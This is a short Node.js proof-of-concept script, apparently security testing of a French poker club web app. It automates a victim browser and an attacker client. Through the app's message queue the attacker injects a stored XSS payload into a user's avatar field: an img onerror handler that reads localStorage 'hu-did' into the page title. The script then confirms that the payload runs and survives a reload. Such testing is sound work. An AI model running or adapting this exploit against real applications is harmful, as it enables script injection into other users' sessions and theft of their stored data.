const M=require('./mq.js');
(async()=>{const L=await require('./lib.js')();const v=await L.mk('V','Victime');
await v.evaluate(()=>{showView('ch-amis');});await v.waitForTimeout(500);
await v.click('#ccreate').catch(e=>console.log('no ccreate',e.message));await v.waitForTimeout(3000);
const code=await v.evaluate(()=>__m.CL&&__m.CL.code);console.log('table privée de la victime:',code);
const a=M();await a.ready;const T='pokerclubfr7/v1/c-'+code;
const pay='"><img src=x onerror="window.__XSS=(window.__XSS||0)+1;document.title=\'PWNED \'+localStorage.getItem(\'hu-did\')">';
const iv=setInterval(()=>a.pub(T,JSON.stringify({from:'atk00001',q:Date.now()+'',k:'p',p:{app:'club1',host:false,cid:'cidatk01',uid:'atkatk01',nick:'Gentil',av:pay}})),1000);
await v.waitForTimeout(8000);
console.log('hu-met:',await v.evaluate(()=>localStorage.getItem('hu-met')));
await v.evaluate(()=>frOpen());await v.waitForTimeout(1000);
console.log('XSS exécuté ?',await v.evaluate(()=>[window.__XSS,document.title]));
await v.screenshot({path:'shots/xss_met.png'});clearInterval(iv);
// relance de l'appli : la charge reste stockée
await v.reload();await v.waitForTimeout(3000);await v.evaluate(()=>frOpen());await v.waitForTimeout(800);
console.log('après rechargement, XSS ?',await v.evaluate(()=>[window.__XSS,document.title]));
console.log(L.errs.slice(0,5));a.close();await L.b.close();process.exit(0);})();
